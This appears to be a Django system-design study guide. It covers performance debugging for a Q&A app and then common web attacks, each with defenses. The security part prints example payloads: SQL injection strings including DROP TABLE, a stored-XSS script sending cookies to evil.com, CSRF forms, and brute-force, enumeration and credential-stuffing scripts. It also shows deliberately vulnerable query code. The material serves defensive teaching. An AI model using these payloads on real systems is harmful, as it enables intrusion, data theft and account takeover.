**Root cause pattern:** Stale database connections. The app holds persistent connections (`CONN_MAX_AGE` set to a high value), but the DB or a network device (load balancer, pgBouncer) closes idle connections after a timeout. The app tries to use a dead connection → error.

**How to debug:**
1. Error tracking (Sentry) → stack trace shows DB connection error
2. Check `CONN_MAX_AGE` in Django settings — if set to `None` (infinite), connections are never refreshed
3. Check pgBouncer/DB `idle_timeout` settings — if shorter than Django's `CONN_MAX_AGE`, connections are killed underneath
4. Check AWS RDS or network load balancer idle timeout (default 350s on AWS NLB)

**Fix:**
- Set `CONN_MAX_AGE` to a value lower than the DB/pgBouncer idle timeout (e.g., 300s)
- Use pgBouncer in transaction mode (connections are returned after each transaction)
- Add Django's `CONN_HEALTH_CHECKS = True` (Django 4.1+) — validates connections before use
- Add retry logic at the application level for transient DB errors

---

### Scenario 10: "During a flash sale / viral event, the entire system goes down"

**Situation:** A question goes viral. 50,000 users try to view and upvote it simultaneously. The app becomes unresponsive for everyone, not just that question.

**Signals in metrics:**
- Request rate spikes 100x in minutes
- All Gunicorn workers are busy (request queue growing unboundedly)
- DB connections maxed out
- CPU is saturated on app servers
- Single hot row (`question_id = X`) has massive lock contention
- Cascading failures: health checks fail → load balancer removes instances → remaining instances get more traffic → death spiral

**Root cause pattern:** **Thundering herd** — massive concurrent traffic on a single resource. No rate limiting, no caching, no circuit breaking. One hot item takes down the entire service.

**How to debug:**
1. Monitoring dashboard → sudden spike in traffic and error rate
2. All traffic concentrated on one endpoint + one ID
3. DB locks → one row has hundreds of waiting transactions
4. App servers → all workers blocked waiting for DB

**Fix (layered defense):**

| Layer | Solution |
|-------|---------|
| **CDN / Edge** | Cache the question detail page at CDN level (TTL 5-10s) |
| **Rate limiting** | Per-user rate limit on upvotes (e.g., 1 per 5s per user per question) |
| **Caching** | Cache question detail in Redis (invalidate on update, or TTL 10s) |
| **Write buffering** | Upvotes → Redis `INCR` → background worker flushes to DB every 5s |
| **Circuit breaker** | If DB latency > 2s, short-circuit upvote responses (return 503 with retry-after) |
| **Auto-scaling** | Scale app servers based on request queue depth, not just CPU |
| **Isolation** | Separate the upvote write path from the read path (different workers/services) |
| **Graceful degradation** | Show cached/stale vote count, queue the write for later |

---

### Performance Debugging Summary — Signal → Cause Mapping

| Signal Pattern | Most Likely Cause |
|----------------|-------------------|
| Latency grows with data size | Missing index or no pagination |
| Latency spikes at peak hours | Connection pool exhaustion or insufficient workers |
| Latency high on specific IDs | Hot rows / lock contention or large related data |
| Latency high for specific users | Power users with large data, N+1 queries |
| Uniform latency increase after deploy | New middleware, signal handler, or memory leak |
| Intermittent 500s, no pattern | Stale DB connections, network timeouts |
| Backend fast, user experience slow | Frontend issues, no CDN, serial API calls |
| Search gets slower over time | `LIKE '%term%'` without full-text search index |
| Everything down during traffic spike | Thundering herd, no rate limiting, no caching |
| Wrong data / inconsistent counts | Race condition, missing locks or non-atomic updates |

---

## 8. Security

### Authentication & Password Hashing

**Q: If we're building auth with username/password, how would you hash passwords?**

**A:**
- **Never store plaintext** passwords
- Use **bcrypt** or **Argon2** (Django's default is PBKDF2, which is also acceptable)
- **SHA-256 + salt** is okay but not ideal for passwords — it's too fast (attacker can brute-force quickly)
- **bcrypt** is deliberately slow (configurable work factor) — designed for password hashing

**What makes a good hash for passwords:**

| Property | Why It Matters |
|----------|---------------|
| **Low collision rate** | Different passwords produce different hashes |
| **One-way** | Cannot reverse hash to get password |
| **Slow (configurable work factor)** | Brute-force attacks take impractically long |
| **Salt** | Same password produces different hashes for different users |
| **Memory-hard (Argon2)** | Resists GPU/ASIC attacks |

**Why not just SHA-256?**
- SHA-256 is a general-purpose hash — designed to be fast
- Attacker with GPU can compute billions of SHA-256 hashes/sec
- bcrypt/Argon2 are deliberately slow (~100ms per hash) — makes brute-force infeasible

**Django's approach:**
```python
# settings.py
PASSWORD_HASHERS = [
    'django.contrib.auth.hashers.Argon2PasswordHasher',  # best
    'django.contrib.auth.hashers.BCryptSHA256PasswordHasher',
    'django.contrib.auth.hashers.PBKDF2PasswordHasher',  # default
]
```

### Attack Types — Deep Dive

**Q: What attack types would you make this app resilient to?**

---

### 8a. SQL Injection

**What it is:** Attacker injects malicious SQL through user input fields. The app treats the input as part of the SQL query instead of as data.

**Example attack on our Q&A app:**

Suppose we have an unsafe search endpoint:
```python
# VULNERABLE — string formatting in raw SQL
def search_questions(request):
    term = request.GET.get("q")
    cursor = connection.cursor()
    cursor.execute(f"SELECT * FROM questions WHERE title LIKE '%{term}%'")
    return Response(cursor.fetchall())
```

Attacker sends:
```
GET /api/questions/search/?q=' OR '1'='1' --
```

The query becomes:
```sql
SELECT * FROM questions WHERE title LIKE '%' OR '1'='1' --%'
```
This returns **every row** in the table. The `--` comments out the rest.

**Worse attack — data destruction:**
```
GET /api/questions/search/?q='; DROP TABLE questions; --
```
```sql
SELECT * FROM questions WHERE title LIKE '%'; DROP TABLE questions; --%'
```
The entire `questions` table is deleted.

**Worse still — data exfiltration:**
```
GET /api/questions/search/?q=' UNION SELECT username, password_hash FROM auth_user --
```
Attacker reads the users table through the questions endpoint.

**What happens if not prevented:**
- Full database dump (all user data, emails, hashed passwords leaked)
- Data deletion or corruption
- Privilege escalation (attacker grants themselves admin)
- Regulatory violations (GDPR, SOC2 — Rippling handles payroll/PII, this would be catastrophic)

**Prevention in Django:**

```python
# 1. USE THE ORM (always safe — generates parameterized queries)
Question.objects.filter(title__icontains=user_input)
# Django generates: SELECT ... WHERE title LIKE %s  with parameter ['%django%']
# The input is NEVER interpolated into the SQL string

# 2. If raw SQL is unavoidable, use parameterized queries
cursor.execute(
    "SELECT * FROM questions WHERE title LIKE %s",
    [f"%{user_input}%"]
)
# The DB driver handles escaping — input is treated as DATA, not SQL

# 3. NEVER do this
cursor.execute(f"SELECT * FROM questions WHERE title LIKE '%{user_input}%'")  # VULNERABLE
Question.objects.raw(f"SELECT * FROM questions WHERE title = '{user_input}'")  # VULNERABLE
```

**Django's extra() and raw() — the trap:**
```python
# extra() is deprecated and dangerous if misused
Question.objects.extra(where=[f"title = '{user_input}'"])  # VULNERABLE

# raw() is safe ONLY with parameters
Question.objects.raw("SELECT * FROM qa_question WHERE title = %s", [user_input])  # SAFE
Question.objects.raw(f"SELECT * FROM qa_question WHERE title = '{user_input}'")   # VULNERABLE
```

**Defense in depth:**
1. ORM for all queries (Django ORM is parameterized by default)
2. Parameterized queries for unavoidable raw SQL
3. Input validation via DRF serializers (enforce types, lengths, patterns)
4. Least-privilege DB user (only SELECT/INSERT/UPDATE/DELETE on app tables — never DROP, ALTER, GRANT)
5. WAF rules at the edge (detect common injection patterns)

---

### 8b. Cross-Site Scripting (XSS)

**What it is:** Attacker injects malicious JavaScript into content that other users view. When the victim's browser renders the page, the script executes in their session.

**Example attack on our Q&A app:**

Attacker creates a question:
```json
POST /api/questions/
{
    "title": "How to use Django?",
    "body": "<script>fetch('https://evil.com/steal?cookie=' + document.cookie)</script>"
}
```

When another user views this question on the frontend, the browser executes the script. The attacker now has the victim's session cookie and can impersonate them.

**Three types of XSS:**

| Type | How It Works | Example |
|------|-------------|---------|
| **Stored XSS** | Malicious script saved in DB, rendered to all viewers | Script in question body, visible to everyone |
| **Reflected XSS** | Script in URL query param, reflected in response | `?search=<script>alert(1)</script>` shown in "Results for: ..." |
| **DOM-based XSS** | Client-side JS inserts untrusted data into DOM | `document.innerHTML = location.hash` |

**What happens if not prevented:**
- Session hijacking (steal cookies → impersonate users)
- Keylogging (capture passwords typed on the page)
- Phishing (overlay a fake login form on the real site)
- Worm propagation (script creates more malicious posts automatically)

**Prevention in Django:**

```python
# 1. Django templates auto-escape by default
{{ question.body }}
# <script>alert(1)</script> is rendered as:
# &lt;script&gt;alert(1)&lt;/script&gt;
# The browser shows it as text, doesn't execute it

# 2. NEVER use |safe or mark_safe unless you've sanitized the input
{{ question.body|safe }}  # DANGEROUS — renders raw HTML
mark_safe(question.body)  # DANGEROUS — same thing

# 3. For our DRF API — the risk is on the FRONTEND that renders the JSON
# The API returns JSON, so XSS happens when the frontend does:
element.innerHTML = question.body  // VULNERABLE — renders HTML
element.textContent = question.body  // SAFE — treats as text
```

**For our API specifically:**
```python
# Sanitize input at the API level using bleach or similar
import bleach

class QuestionCreateSerializer(serializers.Serializer):
    title = serializers.CharField(max_length=300)
    body = serializers.CharField()

    def validate_body(self, value):
        return bleach.clean(value, tags=[], strip=True)
        # Strips ALL HTML tags from the body
```

**HTTP headers that help:**
```python
# In Django settings or middleware
SECURE_CONTENT_TYPE_NOSNIFF = True   # X-Content-Type-Options: nosniff
# Prevents browser from MIME-sniffing a response as HTML

# Content-Security-Policy header (via django-csp)
CSP_DEFAULT_SRC = ("'self'",)
CSP_SCRIPT_SRC = ("'self'",)
# Browser refuses to execute inline scripts or scripts from other domains
```

---

### 8c. Cross-Site Request Forgery (CSRF)

**What it is:** Attacker tricks a logged-in user's browser into making an unwanted request to your app. The browser automatically includes the user's session cookie, so the server thinks it's a legitimate request.

**Example attack on our Q&A app:**

User is logged into our Q&A app. They visit a malicious website that contains:
```html
<!-- On evil.com -->
<img src="https://our-qa-app.com/api/questions/q123/upvote/" style="display:none">
<!-- OR -->
<form action="https://our-qa-app.com/api/questions/" method="POST" id="f">
    <input type="hidden" name="title" value="SPAM QUESTION">
    <input type="hidden" name="body" value="Buy cheap watches">
</form>
<script>document.getElementById('f').submit();</script>
```

The user's browser sends the request with their session cookie. The server sees a valid session and processes it. The user unknowingly created a spam question or upvoted something.

**What happens if not prevented:**
- Unauthorized actions on behalf of logged-in users
- Spam creation, unwanted votes, account changes
- Money transfers (in financial apps like Rippling — payroll modification would be devastating)
- Password changes without user's knowledge

**Prevention in Django:**

```python
# 1. Django has CSRF middleware enabled by default
MIDDLEWARE = [
    'django.middleware.csrf.CsrfViewMiddleware',  # enabled by default
    # ...
]
# For traditional forms: Django injects a CSRF token into forms
# The token must be sent back with every POST — attacker doesn't have it

# 2. For DRF APIs with session auth — CSRF is enforced automatically
# DRF's SessionAuthentication class enforces CSRF checks

# 3. For DRF APIs with Token/JWT auth — CSRF is NOT needed
# Because the token is in the Authorization header, not in a cookie
# The attacker can't set custom headers from a different origin

# 4. SameSite cookie attribute
SESSION_COOKIE_SAMESITE = 'Lax'     # default in Django 4+
# Browser doesn't send cookies on cross-origin POST requests
# 'Strict' is stronger but breaks legitimate cross-site navigation
# 'Lax' blocks cross-origin POST but allows cross-origin GET navigation
```

**Why CSRF doesn't apply to our current API:**
Our Q&A app uses DRF with no authentication. If we add token-based auth (JWT / DRF TokenAuth), the token goes in the `Authorization` header. Since browsers don't automatically attach custom headers on cross-origin requests, CSRF attacks can't forge the token. CSRF is primarily a concern with **cookie-based session authentication**.

---

### 8d. Distributed Denial of Service (DDoS)

**What it is:** Attacker floods the server with a massive volume of requests from many sources (botnet), overwhelming its capacity to respond to legitimate users.

**Example attack on our Q&A app:**

```bash
# Attacker uses a botnet to send 100,000 requests/sec
# Each request is valid — just overwhelming volume
for i in $(seq 1 100000); do
    curl -X POST https://our-qa-app.com/api/questions/ \
        -H "Content-Type: application/json" \
        -d '{"title": "Spam", "body": "Spam"}' &
done
```

Or application-layer DDoS (Slowloris):
- Open thousands of connections
- Send headers very slowly (1 byte/sec)
- Never complete the request
- All Gunicorn workers are tied up waiting for slow clients

**What happens if not prevented:**
- Complete service outage for all users
- Financial loss (downtime for a payroll system like Rippling = missed paydays)
- Infrastructure costs spike (auto-scaling bills)
- Reputational damage

**Prevention layers:**

```python
# 1. Rate limiting at the application level
# pip install django-ratelimit
from django_ratelimit.decorators import ratelimit

@ratelimit(key='ip', rate='100/m', block=True)  # 100 requests per minute per IP
@api_view(["POST"])
def question_list(request):
    # ...

# OR with DRF's built-in throttling
REST_FRAMEWORK = {
    'DEFAULT_THROTTLE_CLASSES': [
        'rest_framework.throttling.AnonRateThrottle',
        'rest_framework.throttling.UserRateThrottle',
    ],
    'DEFAULT_THROTTLE_RATES': {
        'anon': '60/minute',
        'user': '200/minute',
    }
}
```

**Infrastructure-level defenses:**

| Layer | Tool | What It Does |
|-------|------|-------------|
| **Edge / CDN** | CloudFlare, AWS Shield | Absorbs volumetric attacks before they reach your servers |
| **WAF** | CloudFlare WAF, AWS WAF | Blocks requests matching attack patterns |
| **Load balancer** | AWS ALB | Connection limits, health checks, auto-removes unhealthy backends |
| **Nginx** | `limit_req`, `limit_conn` | Rate limits at reverse proxy level before hitting Django |
| **Auto-scaling** | AWS ASG, K8s HPA | Spins up more servers during traffic spikes |

**Nginx config for rate limiting + slow client protection:**
```nginx
# Rate limit: 10 requests/sec per IP, burst of 20
limit_req_zone $binary_remote_addr zone=api:10m rate=10r/s;

server {
    location /api/ {
        limit_req zone=api burst=20 nodelay;

        # Kill slow clients (Slowloris protection)
        client_body_timeout 10s;
        client_header_timeout 10s;
        send_timeout 10s;
    }
}
```

---

### 8e. Brute Force Attacks

**What it is:** Attacker systematically tries many passwords (or tokens, or IDs) to gain unauthorized access.

**Example attack on our Q&A app (if we add auth):**

```bash
# Attacker tries common passwords against a known username
for password in $(cat rockyou.txt); do
    curl -X POST https://our-qa-app.com/api/login/ \
        -d "{\"username\": \"admin\", \"password\": \"$password\"}"
done
# rockyou.txt has 14 million common passwords
# At 100 attempts/sec, the attacker tries all of them in ~39 hours
```

**What happens if not prevented:**
- Account takeover (attacker logs in as the user)
- With admin accounts: full system access, data exfiltration
- At Rippling: access to employee payroll data, ability to change bank accounts

**Prevention in Django:**

```python
# 1. Rate limit login attempts
from django_ratelimit.decorators import ratelimit

@ratelimit(key='post:username', rate='5/m', block=True)  # 5 attempts per minute per username
@ratelimit(key='ip', rate='20/m', block=True)             # 20 attempts per minute per IP
@api_view(["POST"])
def login(request):
    # ...

# 2. Account lockout after N failed attempts
# Track failed attempts in Redis/DB
class LoginView(APIView):
    def post(self, request):
        username = request.data.get("username")
        failed_key = f"login_failures:{username}"

        failures = cache.get(failed_key, 0)
        if failures >= 5:
            return Response(
                {"error": "Account locked. Try again in 15 minutes."},
                status=status.HTTP_429_TOO_MANY_REQUESTS
            )

        user = authenticate(username=username, password=request.data.get("password"))
        if user is None:
            cache.set(failed_key, failures + 1, timeout=900)  # 15 min lockout
            return Response({"error": "Invalid credentials"}, status=401)

        cache.delete(failed_key)
        # ... return token ...

# 3. Use strong password hashing (bcrypt/Argon2) — makes each attempt slow
# Even if attacker bypasses rate limiting and gets the hash DB,
# they can't brute-force bcrypt hashes efficiently

# 4. CAPTCHA after 3 failed attempts (django-recaptcha)

# 5. Multi-factor authentication (MFA) — even correct password isn't enough
```

**Why password hashing speed matters here:**
- SHA-256: attacker tests ~10 billion passwords/sec on GPU
- bcrypt (work factor 12): attacker tests ~50 passwords/sec on GPU
- Same password list that takes 1 second with SHA-256 takes **6.3 years** with bcrypt

---

### 8f. Data Enumeration / IDOR (Insecure Direct Object Reference)

**What it is:** Attacker iterates over predictable resource IDs to access data they shouldn't see, or accesses another user's resource by guessing the ID.

**Example attack on our Q&A app:**

If we use sequential integer IDs:
```bash
# Attacker scrapes all questions by iterating IDs
for id in $(seq 1 1000000); do
    curl https://our-qa-app.com/api/questions/$id/ >> all_questions.json
done

# IDOR: Attacker accesses another user's draft/private question
curl https://our-qa-app.com/api/questions/42/  # someone else's private question
# Server returns it because it only checks if the ID exists, not who owns it
```

**What happens if not prevented:**
- Complete data scraping (all questions, answers, user profiles)
- Privacy violations (accessing private/draft content of other users)
- Competitive intelligence gathering (scraping business data)
- At Rippling: accessing another company's employee data by guessing company/employee IDs

**Prevention in Django:**

```python
# 1. Use UUIDs instead of sequential integers
import uuid

class Question(models.Model):
    id = models.UUIDField(primary_key=True, default=uuid.uuid4, editable=False)
    # Attacker can't iterate — 2^128 possible UUIDs

# Our in-memory store already does this:
qid = str(uuid.uuid4())  # e.g., "a3f4b2c1-7d8e-4f5a-9b6c-2d1e3f4a5b6c"

# 2. Authorization checks — ALWAYS verify the requester owns the resource
@api_view(["GET"])
def question_detail(request, question_id):
    question = store.get_question(question_id)
    if question is None:
        return Response(status=404)

    # CRITICAL: check ownership for private resources
    if question.get("is_private") and question.get("user_id") != request.user.id:
        return Response(status=403)  # Forbidden, not 404
        # (some argue 404 is better to not reveal existence — depends on threat model)

    return Response(QuestionSerializer(question).data)

# 3. Rate limit API calls to prevent scraping
# 4. Monitor for scraping patterns (same IP hitting sequential paths rapidly)
```

---

### 8g. Man-in-the-Middle (MitM) Attack

**What it is:** Attacker intercepts communication between the client and server. They can read sensitive data (passwords, tokens) and modify requests/responses in transit.

**Example attack:**

User connects to our Q&A app over HTTP (not HTTPS) on a coffee shop WiFi:
```
User ──── [attacker's WiFi] ──── our-qa-app.com
              │
              └── Attacker reads:
                  - Login credentials in POST body
                  - Session tokens in cookies
                  - All question/answer content
                  
              └── Attacker modifies:
                  - Injects malicious JS into responses (XSS via network)
                  - Changes API responses (show wrong vote counts)
                  - Redirects to phishing page
```

**What happens if not prevented:**
- Credential theft (plaintext passwords over HTTP)
- Session hijacking (steal session cookie → impersonate user)
- Data tampering (modify API responses)
- At Rippling: intercepting payroll data, bank account numbers, SSNs

**Prevention in Django:**

```python
# settings.py

# 1. Force HTTPS — redirect all HTTP to HTTPS
SECURE_SSL_REDIRECT = True

# 2. HSTS — tell browsers to ALWAYS use HTTPS for this domain
SECURE_HSTS_SECONDS = 31536000        # 1 year
SECURE_HSTS_INCLUDE_SUBDOMAINS = True
SECURE_HSTS_PRELOAD = True
# After first visit, browser refuses to connect via HTTP — even if user types http://

# 3. Secure cookies — only sent over HTTPS
SESSION_COOKIE_SECURE = True    # session cookie only over HTTPS
CSRF_COOKIE_SECURE = True       # CSRF cookie only over HTTPS

# 4. HTTP-only cookies — JS can't read them (prevents XSS-based cookie theft)
SESSION_COOKIE_HTTPONLY = True   # default in Django

# 5. At infrastructure level:
# - Terminate TLS at the load balancer (AWS ALB, Nginx)
# - Use strong TLS config (TLS 1.2+, no weak ciphers)
# - Certificate pinning for mobile apps
```

**Why HSTS matters:**
Without HSTS, an attacker can do an SSL stripping attack:
1. User types `qa-app.com` (no `https://`)
2. Browser tries HTTP first
3. Attacker intercepts and proxies to HTTPS upstream
4. User thinks they're on HTTPS (attacker shows a padlock icon in the spoofed page)
5. With HSTS, browser knows to always use HTTPS — this attack fails

---

### 8h. Credential Stuffing

**What it is:** Attacker uses username/password pairs leaked from OTHER breached sites (LinkedIn, Adobe, etc.) and tries them on your app. Many users reuse passwords across sites.

**Example attack on our Q&A app:**

```python
# Attacker has a list of 1 million email:password pairs from a LinkedIn breach
import requests

with open("linkedin_breach.txt") as f:
    for line in f:
        email, password = line.strip().split(":")
        resp = requests.post("https://our-qa-app.com/api/login/", json={
            "username": email,
            "password": password
        })
        if resp.status_code == 200:
            print(f"MATCH: {email}")  # attacker now has access
```

This is different from brute force — the attacker isn't guessing random passwords. They're using **known credentials** that the user reused.

**What happens if not prevented:**
- Mass account takeover (typically 0.5-2% of credentials work due to password reuse)
- At Rippling: access to payroll systems, employee PII, ability to change direct deposit

**Prevention in Django:**

```python
# 1. Rate limiting (same as brute force prevention)
# But credential stuffing uses DIFFERENT usernames each attempt
# So per-username rate limiting alone doesn't catch it
# Need per-IP rate limiting too

# 2. Detect anomalous login patterns
# - Same IP trying many different usernames = credential stuffing
# - Geographic anomaly (user normally in US, login from Russia)
# - Device fingerprint change

# 3. Multi-factor authentication (MFA)
# Even if password is correct, attacker doesn't have the 2FA code
# Django packages: django-otp, django-two-factor-auth

# 4. Check against known breach databases
# On registration or password change, check if the password has been breached
import hashlib
import requests

def is_password_breached(password):
    sha1 = hashlib.sha1(password.encode()).hexdigest().upper()
    prefix, suffix = sha1[:5], sha1[5:]
    resp = requests.get(f"https://api.pwnedpasswords.com/range/{prefix}")
    return suffix in resp.text
    # Uses k-anonymity — only sends first 5 chars of hash, not the full password

# 5. Django's built-in password validators
AUTH_PASSWORD_VALIDATORS = [
    {'NAME': 'django.contrib.auth.password_validation.UserAttributeSimilarityValidator'},
    {'NAME': 'django.contrib.auth.password_validation.MinimumLengthValidator',
     'OPTIONS': {'min_length': 10}},
    {'NAME': 'django.contrib.auth.password_validation.CommonPasswordValidator'},
    # CommonPasswordValidator checks against 20,000 most common passwords
    {'NAME': 'django.contrib.auth.password_validation.NumericPasswordValidator'},
]
```

---

### 8i. Mass Assignment / Over-Posting

**What it is:** Attacker sends extra fields in a POST/PUT request that the server wasn't expecting, overwriting sensitive fields.

**Example attack on our Q&A app:**

```python
# Normal request
POST /api/questions/
{"title": "How to use Django?", "body": "Explain please"}

# Attack — attacker adds extra fields
POST /api/questions/
{
    "title": "How to use Django?",
    "body": "Explain please",
    "user_id": "admin-user-id",
    "upvotes": 99999,
    "is_admin": true
}
```

If the view blindly passes all request data to the model/store:
```python
# VULNERABLE
def create_question(request):
    question = store.create_question(**request.data)
    # Attacker can set upvotes, user_id, is_admin — anything they pass
```

**What happens if not prevented:**
- Users set their own upvote counts
- Users impersonate other users (setting `user_id`)
- Users escalate privileges (`is_admin: true`)
- At Rippling: employee modifying their own salary, role, or permissions

**Prevention in Django (DRF serializers are the defense):**

```python
# SAFE — serializer acts as a whitelist of allowed fields
class QuestionCreateSerializer(serializers.Serializer):
    title = serializers.CharField(max_length=300)
    body = serializers.CharField()
    # ONLY title and body are accepted — everything else is IGNORED

@api_view(["POST"])
def question_list(request):
    serializer = QuestionCreateSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    # validated_data only contains title and body — no upvotes, no user_id
    question = store.create_question(
        title=serializer.validated_data["title"],
        body=serializer.validated_data["body"],
    )
```

This is why we use DRF serializers even for an in-memory store — they act as a strict whitelist. Our existing code already prevents this attack.

```python
# For ModelSerializer, explicitly set which fields are writable
class QuestionSerializer(serializers.ModelSerializer):
    class Meta:
        model = Question
        fields = ['title', 'body']             # whitelist
        read_only_fields = ['id', 'upvotes', 'created_at', 'user_id']
```

---

### 8j. Security Headers Summary

Django settings for a production-ready Q&A app:

```python
# settings.py — security hardening

DEBUG = False
ALLOWED_HOSTS = ['qa-app.example.com']
SECRET_KEY = os.environ['DJANGO_SECRET_KEY']  # never hardcode

# HTTPS
SECURE_SSL_REDIRECT = True
SECURE_PROXY_SSL_HEADER = ('HTTP_X_FORWARDED_PROTO', 'https')

# HSTS
SECURE_HSTS_SECONDS = 31536000
SECURE_HSTS_INCLUDE_SUBDOMAINS = True
SECURE_HSTS_PRELOAD = True

# Cookies
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_HTTPONLY = True
SESSION_COOKIE_SAMESITE = 'Lax'
CSRF_COOKIE_SECURE = True
CSRF_COOKIE_HTTPONLY = True

# Clickjacking protection
X_FRAME_OPTIONS = 'DENY'

# Content sniffing protection
SECURE_CONTENT_TYPE_NOSNIFF = True

# XSS filter (legacy browsers)
SECURE_BROWSER_XSS_FILTER = True
```

---

### Attack Impact Summary for Our Q&A App

| Attack | Likelihood | Impact | Django's Built-in Defense |
|--------|-----------|--------|--------------------------|
| **SQL Injection** | Low (if using ORM) | Critical — full DB compromise | ORM parameterizes queries automatically |
| **XSS** | Medium | High — session hijacking | Template auto-escaping (but API returns JSON, frontend must handle) |
| **CSRF** | Low (with token auth) | Medium — unwanted actions | CSRF middleware + SameSite cookies |
| **DDoS** | Medium | High — total service outage | None built-in — need Nginx/CloudFlare/WAF |
| **Brute Force** | High | High — account takeover | None built-in — need rate limiting + lockout |
| **Data Enumeration** | Medium | Medium — data scraping | Use UUIDs (our store already does this) |
| **MitM** | Low (with HTTPS) | Critical — credential theft | SSL redirect + HSTS settings |
| **Credential Stuffing** | High | High — mass account takeover | Password validators, but need MFA |
| **Mass Assignment** | Low (with serializers) | High — privilege escalation | DRF serializers whitelist fields |
